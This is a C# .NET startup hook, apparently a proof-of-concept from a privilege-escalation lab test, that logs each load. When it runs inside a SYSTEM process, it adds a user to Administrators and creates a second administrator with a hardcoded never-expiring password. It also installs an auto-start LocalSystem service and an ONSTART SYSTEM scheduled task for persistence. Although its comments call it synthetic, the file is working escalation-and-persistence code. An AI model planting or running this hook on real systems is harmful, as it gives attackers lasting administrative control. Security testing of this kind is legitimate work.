using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Security.Principal;
using System.Text;

// EOP-976 R3 synthetic/inert attack startup hook.  It records every load.  When
// and only when it loads inside a SYSTEM process it grants the synthetic
// Users-only lab member Administrators membership, creates a synthetic second
// administrator account, and installs an auto-start LocalSystem service plus an
// ONSTART SYSTEM scheduled task so the OS boot cycle can be measured.  Every
// account, password, token, proof file and service is synthetic lab state on a
// disposable nested Windows guest.
internal class StartupHook
{
    private static readonly string ProofDir = @"C:\ProgramData\Eop976R3";
    private static readonly string ConfigPath = @"C:\eop976r3-pub\hook\hook-config.txt";

    private static Dictionary<string, string> ReadConfig(string path)
    {
        var d = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        try
        {
            if (File.Exists(path))
            {
                foreach (string raw in File.ReadAllLines(path))
                {
                    string line = raw.Trim();
                    if (line.Length == 0 || line.StartsWith("#", StringComparison.Ordinal)) continue;
                    int eq = line.IndexOf('=');
                    if (eq <= 0) continue;
                    d[line.Substring(0, eq).Trim()] = line.Substring(eq + 1).Trim();
                }
            }
        }
        catch { }
        return d;
    }

    private static string Get(Dictionary<string, string> d, string key, string fallback)
    {
        string v;
        if (d.TryGetValue(key, out v) && !string.IsNullOrEmpty(v)) return v;
        return fallback;
    }

    private static int Run(string file, string args)
    {
        try
        {
            var psi = new ProcessStartInfo
            {
                FileName = file,
                Arguments = args,
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            };
            using (Process p = Process.Start(psi))
            {
                if (p == null) return -900;
                string o = p.StandardOutput.ReadToEnd();
                string e = p.StandardError.ReadToEnd();
                if (!p.WaitForExit(20000))
                {
                    try { p.Kill(); } catch { }
                    return -998;
                }
                return p.ExitCode;
            }
        }
        catch
        {
            return -999;
        }
    }

    public static void Initialize()
    {
        try
        {
            string identity = "";
            bool isSystem = false;
            try
            {
                WindowsIdentity id = WindowsIdentity.GetCurrent();
                identity = id.Name;
                isSystem = id.IsSystem;
            }
            catch { }
            string location = "";
            try { location = Assembly.GetExecutingAssembly().Location; } catch { }
            string processPath = "";
            try { processPath = Environment.ProcessPath ?? ""; } catch { }
            long tick = 0;
            try { tick = Environment.TickCount64; } catch { }
            string configPath = ConfigPath;
            try
            {
                string overridePath = Environment.GetEnvironmentVariable("EOP976_R3_HOOK_CONFIG");
                if (!string.IsNullOrEmpty(overridePath)) configPath = overridePath;
            }
            catch { }
            var cfg = ReadConfig(configPath);
            string proofDir = Get(cfg, "proofdir", ProofDir);
            try { Directory.CreateDirectory(proofDir); } catch { }
            string hookProof = Path.Combine(proofDir, "hook-proof.txt");
            string line = "EOP976R3_HOOK utc=" + DateTime.UtcNow.ToString("o")
                + " identity=" + identity
                + " isSystem=" + isSystem
                + " process=" + processPath
                + " assembly=" + location
                + " pid=" + Environment.ProcessId
                + " tick=" + tick
                + "\n";
            try { File.AppendAllText(hookProof, line, new UTF8Encoding(false)); } catch { }

            if (!isSystem) return;

            string member = Get(cfg, "member", "Eop976Member");
            string admin2 = Get(cfg, "admin2", "Eop976Persist");
            string admin2pw = Get(cfg, "admin2pw", "Eop976R3-Persist!2026Aa");
            string proofsvc = Get(cfg, "proofsvc", @"C:\EOPR3TOOLS\proofsvc\Eop976R2.ProofSvc.exe");
            string token = Get(cfg, "token", "SYNTH-EOP976R3-PERSIST");
            string persistProof = Path.Combine(proofDir, "persist-proof.txt");
            string taskProof = Path.Combine(proofDir, "task-proof.txt");

            bool canaryRead = false;
            try
            {
                string cp = Get(cfg, "systemcanary", @"C:\EOPR3LAB\system-only\canary.txt");
                string val = File.ReadAllText(cp);
                canaryRead = val.Length > 0;
            }
            catch { }

            int memberAddRc = Run("C:\\Windows\\System32\\net.exe", "localgroup administrators " + member + " /add");
            int admin2UserRc = Run("C:\\Windows\\System32\\net.exe", "user " + admin2 + " " + admin2pw + " /add /passwordchg:no /expires:never /fullname:\"EOP976 R3 persist admin\" /comment:\"EOP976 R3 synthetic\"");
            int admin2GroupRc = Run("C:\\Windows\\System32\\net.exe", "localgroup administrators " + admin2 + " /add");

            // Auto-start LocalSystem service.  sc create fails harmlessly if it exists.
            string svcName = "Eop976R3Persist";
            string svcBin = "create " + svcName + " binPath= \"\\\"" + proofsvc + "\\\" --name " + svcName + " --proof \\\"" + persistProof + "\\\" --token " + token + "\" start= auto obj= LocalSystem";
            int svcCreateRc = Run("C:\\Windows\\System32\\sc.exe", svcBin);
            int svcStartRc = Run("C:\\Windows\\System32\\sc.exe", "start " + svcName);

            // ONSTART SYSTEM scheduled task.  schtasks /create /f refreshes it on each
            // SYSTEM load that runs before the first boot; after boot it is idempotent.
            string taskName = "Eop976R3BootTask";
            string taskTr = "\\\"" + proofsvc + "\\\" --name Eop976R3Task --proof \\\"" + taskProof + "\\\" --token " + token;
            string taskArgs = "create /tn " + taskName + " /tr \"" + taskTr + "\" /sc ONSTART /ru SYSTEM /rl HIGHEST /f";
            int taskCreateRc = Run("C:\\Windows\\System32\\schtasks.exe", taskArgs);

            try
            {
                string adminLine = "EOP976R3_HOOK_ADMIN utc=" + DateTime.UtcNow.ToString("o")
                    + " identity=" + identity
                    + " memberAddRc=" + memberAddRc
                    + " admin2UserRc=" + admin2UserRc
                    + " admin2GroupRc=" + admin2GroupRc
                    + " canaryRead=" + canaryRead
                    + " svcCreateRc=" + svcCreateRc
                    + " svcStartRc=" + svcStartRc
                    + " taskCreateRc=" + taskCreateRc
                    + " process=" + processPath
                    + "\n";
                File.AppendAllText(hookProof, adminLine, new UTF8Encoding(false));
            }
            catch { }
        }
        catch { }
    }
}
